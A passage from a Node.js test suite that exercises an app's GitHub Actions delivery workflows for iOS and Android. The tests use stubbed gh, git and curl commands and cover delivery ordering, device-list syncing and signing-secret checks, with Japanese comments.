    const r = spawnSync('ruby', ['lane.rb', path.join(source, 'fastlane/Fastfile'), path.join(dir, 'app.aab'), code], { cwd: dir, encoding: 'utf8', env: { ...process.env, LC_ALL: 'C.UTF-8', GOOGLE_APPLICATION_CREDENTIALS: 'x', GITHUB_STEP_SUMMARY: path.join(dir, 'summary') } });
    assert.equal(r.status, 0, r.stderr);
    return [r.stdout.trim(), readFileSync(path.join(dir, 'summary'), 'utf8').includes('送っていない')];
  };
  assert.deepEqual(send('100'), ['', true]);
  assert.deepEqual(send('101'), ['sent', false]);
  // 番号を渡さない store-build.yml は、今までどおり送る
  assert.deepEqual(send(''), ['sent', false]);
  const deliver = withoutComments(readWorkflow('deliver.yml'));
  assert.match(deliver, /version_code: \$\{\{ steps\.version\.outputs\.version_code \}\}/);
  assert.match(deliver, /id: version\n {8}run: \|\n.*build-number\.sh\)\n.*\n {10}echo "version_code=\$ANDROID_VERSION_CODE" >> "\$GITHUB_OUTPUT"/);
});

test('Android follows only a delivered iOS, and a PR must be from the owner', () => {
  const deliver = (delivered, platform, dry_run = 'false') => jobRuns('android-deliver', { inputs: { platform }, needs: {
    preflight: { outputs: { dry_run } }, android: { result: 'success' }, ios: { outputs: { delivered } } } });
  assert.equal(deliver('true'), true);
  assert.equal(deliver(undefined), false);
  assert.equal(deliver(undefined, 'android'), true);
  assert.equal(deliver('true', 'both', 'true'), false);
  // TestFlight で落ちても印が残るように、印は送信より前に出す
  const ios = jobsOf(withoutComments(readWorkflow('deliver.yml'))).find(x => x.name === 'ios').text;
  const mark = ios.indexOf("echo 'delivered=true'");
  assert.ok(mark > 0 && mark < ios.indexOf('ios testflight_internal'));

  const repository = 'kouiso/equus-anatomy';
  const pr = (login, full_name = repository, draft = false) => jobRuns('preflight', { github: {
    repository, repository_owner: 'kouiso', event_name: 'pull_request', event: { pull_request: { draft, head: { repo: { full_name } }, user: { login } } } } });
  assert.equal(pr('kouiso'), true);
  assert.equal(pr('someone'), false);
  assert.equal(pr('kouiso', 'someone/equus-anatomy'), false);
  assert.equal(pr('kouiso', repository, true), false);
});

test('a failed or timed out delivery is reported', () => {
  const run = (result, failed = false, event_name = 'push') => jobRuns('notify', { failed, github: { event_name }, needs: { preflight: { result: 'success' }, ios: { result } } });
  assert.equal(run('failure', true), true);
  assert.equal(run('cancelled'), true);
  assert.equal(run('success'), false);
  assert.equal(run('skipped'), false);
  assert.equal(run('cancelled', false, 'pull_request'), false);
});

test('the device list is remembered only after iOS was delivered', () => {
  const sync = withoutComments(readWorkflow('ios-device-sync.yml')), deliver = withoutComments(readWorkflow('deliver.yml'));
  assert.doesNotMatch(sync, /cache\/save/);
  assert.match(sync, /-f device_digest="\$DIGEST"/);
  const record = jobsOf(deliver).find(x => x.name === 'record-devices').text;
  assert.match(record, /needs\.ios\.outputs\.delivered == 'true'/);
  // 保存する側と探す側で、キーと path が揃っている
  assert.match(record, /key: fad-devices-v2-\$\{\{ inputs\.device_digest \|\| needs\.ios\.outputs\.device_digest \}\}/);
  assert.match(record, /DIGEST: \$\{\{ inputs\.device_digest \|\| needs\.ios\.outputs\.device_digest \}\}/);
  assert.match(sync, /key: fad-devices-v2-\$\{\{ steps\.devices\.outputs\.digest \}\}/);
  for (const text of [sync, record]) assert.match(text, /path: \.device-sync\/devices\.hmac/);
});

test('after a delivery by a person, the device check delivers only when a device was added', t => {
  const dir = realpathSync(mkdtempSync(path.join(os.tmpdir(), 'equus-devices-')));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  symlinkSync(path.join(source, 'scripts'), path.join(dir, 'scripts'));
  for (const [name, body] of Object.entries({ curl: 'cat "$FAD"', bundle: 'exit 0', unzip: 'cat "$PROFILE"', security: 'cat "$4"' })) writeFileSync(path.join(dir, name), `#!/bin/sh\n${body}\n`, { mode: 0o755 });
  const bash = (code, fad, profile = []) => {
    writeFileSync(path.join(dir, 'fad.json'), JSON.stringify({ testerUdids: fad.map(([udid, name]) => ({ udid, name })) }));
    writeFileSync(path.join(dir, 'profile'), `<?xml version="1.0"?><plist version="1.0"><dict><key>ProvisionedDevices</key><array>${profile.map(x => `<string>${x}</string>`).join('')}</array></dict></plist>`);
    for (const name of ['output', 'summary']) writeFileSync(path.join(dir, name), '');
    const r = spawnSync('bash', ['-e', '-c', code], { cwd: dir, encoding: 'utf8', env: {
      PATH: `${dir}:${process.env.PATH}`, FAD: path.join(dir, 'fad.json'), PROFILE: path.join(dir, 'profile'), FAD_ACCESS_TOKEN: 'x', FAD_PROJECT_NUMBER: '1', ASC_KEY_P8: 'k', TEAM_ID: 'T',
      GITHUB_OUTPUT: path.join(dir, 'output'), GITHUB_STEP_SUMMARY: path.join(dir, 'summary') } });
    assert.equal(r.status, 0, r.stderr);
    for (const [udid] of fad) assert.ok(!(r.stdout + r.stderr).includes(udid));
    return Object.fromEntries(readFileSync(path.join(dir, 'output'), 'utf8').split('\n').filter(Boolean).map(x => x.split('=')));
  };
  // 配布と端末の確認の step を、そのまま動かす
  const deliver = (fad, profile) => bash(readWorkflow('deliver.yml').match(/run: (bash scripts\/fad-devices\.sh delivered .*)/)[1], fad, profile).digest;
  const condition = readWorkflow('ios-device-sync.yml').match(/name: Trigger iOS rebuild & redistribute\n +if: (.*)/)[1].replace('outputs.cache-hit', 'outputs.hit');
  const delivers = (saved, fad) => {
    const outputs = bash(`${runOf('ios-device-sync.yml', 'Register FAD device UDIDs to Apple Developer Portal')}\n${runOf('ios-device-sync.yml', 'Count registered devices')}`, fad);
    return Boolean(vm.runInNewContext(condition, { steps: { devices: { outputs }, cache: { outputs: { hit: String(saved === outputs.digest) } } }, github: { event_name: 'schedule' }, inputs: {} }));
  };
  const a = ['a1', 'A'], b = ['b2', 'B'], c = ['c3', 'C'];
  const saved = deliver([a, b], ['A1', 'b2', 'z9']);
  assert.match(saved, /^[0-9a-f]{64}$/);
  assert.equal(delivers(saved, [a, b]), false);
  // 名前や並び順だけの違いは、新しい端末ではない
  assert.equal(delivers(saved, [['b2', 'B2'], a]), false);
  assert.equal(delivers(saved, [a, b, c]), true);
  // IPA に入っていない端末があれば覚えないので、次の確認が配る
  const missed = deliver([a, b, c], ['a1', 'b2']);
  assert.equal(missed, undefined);
  assert.equal(delivers(missed, [a, b, c]), true);

  // 届いた時だけ読み、届いた時だけ保存する
  const step = readWorkflow('deliver.yml').split(/^ {6}- /m).find(x => x.startsWith('name: Note the devices'));
  const notes = (delivered, reused, TARGET = 'prod', device_digest = '') => vm.runInNewContext(step.match(/^ {8}if: (.*)$/m)[1], { steps: { delivered: { outputs: { delivered } }, release: { outputs: { reused } } }, env: { TARGET }, inputs: { device_digest } });
  assert.equal(notes('true', 'false'), true);
  for (const args of [[undefined, 'false'], ['true', 'true'], ['true', 'false', 'stg'], ['true', 'false', 'prod', 'd']]) assert.equal(notes(...args), false, String(args));
  assert.match(step, /^ {8}continue-on-error: true$/m);
  const records = (outputs, inputs = {}, ref = 'refs/heads/main') => jobRuns('record-devices', { inputs: { device_digest: '', ...inputs }, github: { ref }, needs: { ios: { outputs } } });
  assert.equal(records({ delivered: 'true', device_digest: 'd' }), true);
  assert.equal(records({ delivered: 'true', device_digest: '' }), false);
  assert.equal(records({ delivered: '', device_digest: 'd' }), false);
  assert.equal(records({ delivered: 'true', device_digest: 'd' }, {}, 'refs/heads/x'), false);
  assert.equal(records({ delivered: 'true', device_digest: '' }, { device_digest: 'd', provision_ios: true }), true);
  assert.equal(records({ delivered: 'true', device_digest: '' }, { device_digest: 'd' }), false);
  assert.match(readWorkflow('deliver.yml'), /^ {6}device_digest: \$\{\{ steps\.devices\.outputs\.digest \}\}$/m);
});

// 偽の gh・git を置いて、配布の前の確かめを実際に動かす
function runScript(t, script, { env = {}, gh = 'exit 1', git = 'exit 1' }) {
  const dir = realpathSync(mkdtempSync(path.join(os.tmpdir(), 'equus-deliver-')));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  writeFileSync(path.join(dir, 'gh'), `#!/bin/sh\n${gh}\n`, { mode: 0o755 });
  writeFileSync(path.join(dir, 'git'), `#!/bin/sh\n${git}\n`, { mode: 0o755 });
  for (const name of ['output', 'summary', 'missing']) writeFileSync(path.join(dir, name), '');
  const result = spawnSync('bash', [path.resolve(source, script)], {
    cwd: source, encoding: 'utf8',
    env: { PATH: `${dir}:${path.dirname(process.execPath)}:${process.env.PATH}`, HOME: dir, GITHUB_OUTPUT: path.join(dir, 'output'), GITHUB_STEP_SUMMARY: path.join(dir, 'summary'), DELIVER_MISSING: path.join(dir, 'missing'), ...env },
  });
  return { ...result, output: readFileSync(path.join(dir, 'output'), 'utf8'), summary: readFileSync(path.join(dir, 'summary'), 'utf8'), missing: readFileSync(path.join(dir, 'missing'), 'utf8') };
}

// 実行の一覧と、実行ごとの job の一覧を返す偽の gh。絞り込みは本物の jq で動かす
function currentOf(t, runs, { event = 'push', ref = 'refs/heads/main', number = 12, ONLY_SUCCEEDED, AUTO_DELIVER = 'true', jobs = 'cat "$F"' } = {}) {
  const dir = realpathSync(mkdtempSync(path.join(os.tmpdir(), 'equus-runs-')));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  const sorted = runs.filter(Boolean).toSorted((a, b) => b.run_number - a.run_number).map(({ jobs: list = [], ...x }) => {
    writeFileSync(path.join(dir, `${x.run_number}.json`), JSON.stringify({ jobs: list }));
    return { ...x, id: x.run_number };
  });
  writeFileSync(path.join(dir, 'runs.json'), JSON.stringify({ workflow_runs: sorted }));
  const r = runScript(t, 'scripts/deliver-current.sh', {
    gh: `url=; for x; do case "$x" in repos/*) url=$x;; esac; done\nwhile [ "$1" != --jq ]; do shift; done\ncase "$url" in\n*/jobs*) F=\${url##*/runs/}; F="${dir}/\${F%%/*}.json"; latest='.'; case "$url" in *filter=all*) ;; *) latest='(.jobs | map(.run_attempt // 1) | max) as $n | .jobs |= map(select((.run_attempt // 1) == $n))';; esac; ${jobs} | jq "$latest" | jq -r "$2";;\n*status=success*) jq '.workflow_runs |= map(select(.conclusion == "success"))' "${dir}/runs.json" | jq -r "$2";;\n*) n=\${url##*per_page=}; jq ".workflow_runs |= .[:\${n%%&*}]" "${dir}/runs.json" | jq -r "$2";;\nesac`,
    env: { GITHUB_REF: ref, GITHUB_REPOSITORY: 'o/r', GITHUB_RUN_NUMBER: String(number), GITHUB_EVENT_NAME: event, AUTO_DELIVER, ...(ONLY_SUCCEEDED && { ONLY_SUCCEEDED }) },
  });
  return [r.status, r.output];
}
const jobOf = (name, conclusion, mark) => ({ name, conclusion, steps: conclusion === 'skipped' ? [] : [{ name: 'Mark the FAD delivery as done', conclusion: mark ? 'success' : 'skipped' }] });
const androidDone = [jobOf('iOS を作って配る', 'success', true), jobOf('Android を配る', 'success', true)];
const runItem = (run_number, status = 'in_progress', conclusion = null, jobs = conclusion === 'success' ? androidDone : []) => ({ run_number, status, conclusion, jobs });
const go = [0, 'current=true\n'], stop = [0, 'current=false\n'], red = [1, ''];

test('a delivery stops when a newer push run exists, also on a rerun', t => {
  const run = (newest, options) => currentOf(t, [newest], options), item = runItem;
  assert.deepEqual(run(item(12)), go);
  for (const status of ['queued', 'pending', 'in_progress']) assert.deepEqual(run(item(13, status)), stop);
  assert.deepEqual(run(item(13, 'completed', 'success')), stop);
  // 新しい方が届けずに終わっていれば、緑で終わらせない
  for (const conclusion of ['cancelled', 'failure', 'timed_out']) {
    assert.deepEqual(run(item(13, 'completed', conclusion)), red);
    assert.deepEqual(run(item(13, 'completed', conclusion), { event: 'workflow_dispatch' }), red);
  }
  // push の実行が一覧に無ければ、一覧が古い。手で流した実行は、push の一覧に無くて当たり前
  for (const newest of [item(11), undefined]) {
    assert.deepEqual(run(newest), red);
    assert.deepEqual(run(newest, { event: 'workflow_dispatch' }), go);
  }
  assert.deepEqual(run(item(13), { ref: 'refs/pull/1/merge', event: 'pull_request' }), go);
  // iOS に続けて配る Android は、Android まで届けた新しい配布がある時だけ止める
  for (const newest of [item(13), item(13, 'completed', 'cancelled'), undefined]) {
    assert.deepEqual(currentOf(t, [newest, item(11, 'completed', 'success')], { ONLY_SUCCEEDED: 'true' }), go);
  }
  assert.deepEqual(run(item(13, 'completed', 'success'), { ONLY_SUCCEEDED: 'true' }), stop);
  assert.deepEqual(run(item(13), { ONLY_SUCCEEDED: 'false' }), stop);
  const send = jobsOf(withoutComments(readWorkflow('deliver.yml'))).find(x => x.name === 'android-deliver').text;
  assert.match(send, /id: current\n {8}env:\n.*\n {10}ONLY_SUCCEEDED: \$\{\{ github\.run_attempt == 1 && inputs\.platform != 'android' \}\}\n/);
  // 一覧を読めない時は、配ってよい事にしない
  const broken = runScript(t, 'scripts/deliver-current.sh', { env: { GITHUB_REF: 'refs/heads/main', GITHUB_REPOSITORY: 'o/r', GITHUB_RUN_NUMBER: '12', GITHUB_EVENT_NAME: 'workflow_dispatch', AUTO_DELIVER: 'true' } });
  assert.notEqual(broken.status, 0);
  assert.equal(broken.output, '');
});

// 配らずに成功で終わる実行の形。どれも、新しい配布と数えると前の実行の Android が届かない
for (const [name, jobs] of Object.entries({
  'stopped in preflight by a newer push, or ran while AUTO_DELIVER was off': ['Android を作る', 'iOS を作って配る', 'Android を配る'].map(x => jobOf(x, 'skipped')),
  'overtaken while building, before iOS was sent': [jobOf('Android を作る', 'success'), jobOf('iOS を作って配る', 'success', false), jobOf('Android を配る', 'skipped')],
  'sent iOS, but stopped before Android': [jobOf('iOS を作って配る', 'success', true), jobOf('Android を配る', 'success', false)],
})) test(`a run that succeeded without delivering does not stop the Android of an earlier run: ${name}`, t => {
  const empty = runItem(14, 'completed', 'success', jobs), android = { event: 'workflow_dispatch', ONLY_SUCCEEDED: 'true' };
  for (const newer of [[], [runItem(15)], [runItem(15, 'completed', 'failure')]]) assert.deepEqual(currentOf(t, [...newer, empty], android), go);
  // 間に本当に届けた実行があれば、どちらが新しくても止める
  for (const done of [13, 15]) assert.deepEqual(currentOf(t, [runItem(done, 'completed', 'success'), empty], android), stop);
  // 配る前の確かめでも数えない。その手前に動いている物や落ちた物があれば、そちらで決める
  const manual = { event: 'workflow_dispatch' };
  assert.deepEqual(currentOf(t, [empty], manual), go);
  assert.deepEqual(currentOf(t, [runItem(15), empty], manual), stop);
  assert.deepEqual(currentOf(t, [empty, runItem(13, 'completed', 'failure')], manual), red);
});

test('a newer run counts as delivered by its Android step, not by how the run ended', t => {
  const android = { event: 'workflow_dispatch', ONLY_SUCCEEDED: 'true' };
  // Android が届いた後に、ほかの job が動いているか落ちた
  for (const [status, conclusion] of [['in_progress', null], ['completed', 'failure']]) assert.deepEqual(currentOf(t, [runItem(13, status, conclusion, androidDone)], android), stop);
  // 届けた後に再実行されて、最新の回は配らずに終わった
  const rerun = ['iOS を作って配る', 'Android を配る'].map(x => ({ ...jobOf(x, 'skipped'), run_attempt: 2 }));
  assert.deepEqual(currentOf(t, [runItem(13, 'completed', 'success', [...rerun, ...androidDone])], android), stop);
  // 届いたかを読めない時は、古い版で上書きしないように配らず、赤で知らせる
  for (const options of [android, { event: 'workflow_dispatch' }]) for (const jobs of ['exit 1; :', ':']) {
    const [status, output] = currentOf(t, [runItem(13, 'completed', 'success')], { ...options, jobs });
    assert.notEqual(status, 0);
    assert.equal(output, '');
  }
  // 印の名前と条件が、台本の探す物と揃っている
  const script = readFileSync(path.join(source, 'scripts/deliver-current.sh'), 'utf8');
  const { text } = jobsOf(withoutComments(readWorkflow('deliver.yml'))).find(x => x.name === 'android-deliver');
  const steps = text.split(/^ {6}- /m), mark = steps.findIndex(x => x.startsWith('name: Mark the FAD delivery as done\n'));
  assert.match(text, /^ {4}name: Android を配る$/m);
  for (const name of ['Android を配る', 'Mark the FAD delivery as done']) assert.ok(script.includes(`"${name}"`), name);
  assert.match(steps[mark], /if: env\.DRY_RUN != 'true' && steps\.current\.outputs\.current == 'true'\n/);
  assert.match(steps[mark - 1], /^name: Distribute to Firebase App Distribution\n/);
});

test('the signing check names everything missing on both platforms', t => {
  const names = ['ANDROID_KEYSTORE_BASE64', 'ANDROID_KEYSTORE_PASSWORD', 'ANDROID_KEY_ALIAS', 'ANDROID_KEY_PASSWORD', 'ASC_KEY_ID', 'ASC_ISSUER_ID', 'ASC_KEY_P8', 'MATCH_PASSWORD', 'MATCH_SSH_KEY'];
  const all = Object.fromEntries(names.map(x => [`HAS_${x}`, 'true']));
  const repo = files => `[ "$1" = clone ] && exit 0\nprintf '%s\\n' ${files.map(x => `'${x}'`).join(' ')}`;
  const cert = 'certs/distribution/X.p12', profile = 'profiles/adhoc/AdHoc_com.equusanatomy.app.mobileprovision';
  const check = (git, env = {}) => {
    const r = runScript(t, 'scripts/deliver-signing-check.sh', { git, env: { FAD_PLATFORM: 'both', TARGET: 'prod', MATCH_GIT_URL: 'x', ...all, ...env } });
    assert.equal(r.status, 0, r.stderr);
    return r.missing;
  };
  assert.equal(check(repo([cert, profile])), '');
  assert.match(check(repo([cert])), /^ios\t.*com\.equusanatomy\.app の AdHoc の profile\n$/);
  assert.match(check(repo([cert, profile]), { TARGET: 'stg' }), /com\.equusanatomy\.app\.stg の AdHoc/);
  assert.equal(check(repo([cert]), { ALLOW_NEW_PROFILE: 'true' }), '');
  assert.match(check(repo([profile])), /配布用の証明書/);
  assert.match(check('exit 1'), /証明書リポジトリを読む権限/);
  assert.equal(check('exit 1', { FAD_PLATFORM: 'android' }), '');
  const both = check(repo([cert]), { HAS_ANDROID_KEY_ALIAS: 'false', HAS_ASC_KEY_ID: 'false' });
  assert.match(both, /^android\t.*ANDROID_KEY_ALIAS$/m);
  assert.match(both, /^ios\t.*ASC_KEY_ID$/m);
  assert.match(both, /^ios\t.*profile$/m);
});

test('the same device list is not delivered twice at once', t => {
  const dir = realpathSync(mkdtempSync(path.join(os.tmpdir(), 'equus-sync-')));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  const script = path.join(dir, 'trigger.sh');
  writeFileSync(script, runOf('ios-device-sync.yml', 'Trigger iOS rebuild & redistribute'));
  const started = (runs, list = 'cat "$RUNS"') => {
    const log = path.join(dir, 'started');
    writeFileSync(log, '');
    writeFileSync(path.join(dir, 'runs.json'), JSON.stringify({ workflow_runs: runs }));
    const r = runScript(t, script, { gh: `if [ "$1" = api ]; then ${list}; else echo "$*" >> "$LOG"; fi`, env: { DIGEST: 'abc', GITHUB_REPOSITORY: 'o/r', RUNS: path.join(dir, 'runs.json'), LOG: log } });
    return [r.status, readFileSync(log, 'utf8').split('\n').length - 1];
  };
  const run = (status, digest) => ({ status, display_title: `Deliver (device sync ${digest})` });
  assert.deepEqual(started([]), [0, 1]);
  for (const status of ['queued', 'in_progress']) assert.deepEqual(started([run(status, 'abc')]), [0, 0]);
  // 終わった物は、失敗していればもう一度配る。届いた物は cache が止める
  assert.deepEqual(started([run('completed', 'abc'), run('in_progress', 'def')]), [0, 1]);
  const [status, count] = started([], 'exit 1');
  assert.notEqual(status, 0);
  assert.equal(count, 0);
  assert.match(readWorkflow('deliver.yml'), /^run-name: .*format\('Deliver \(device sync \{0\}\)', inputs\.device_digest\)/m);
});
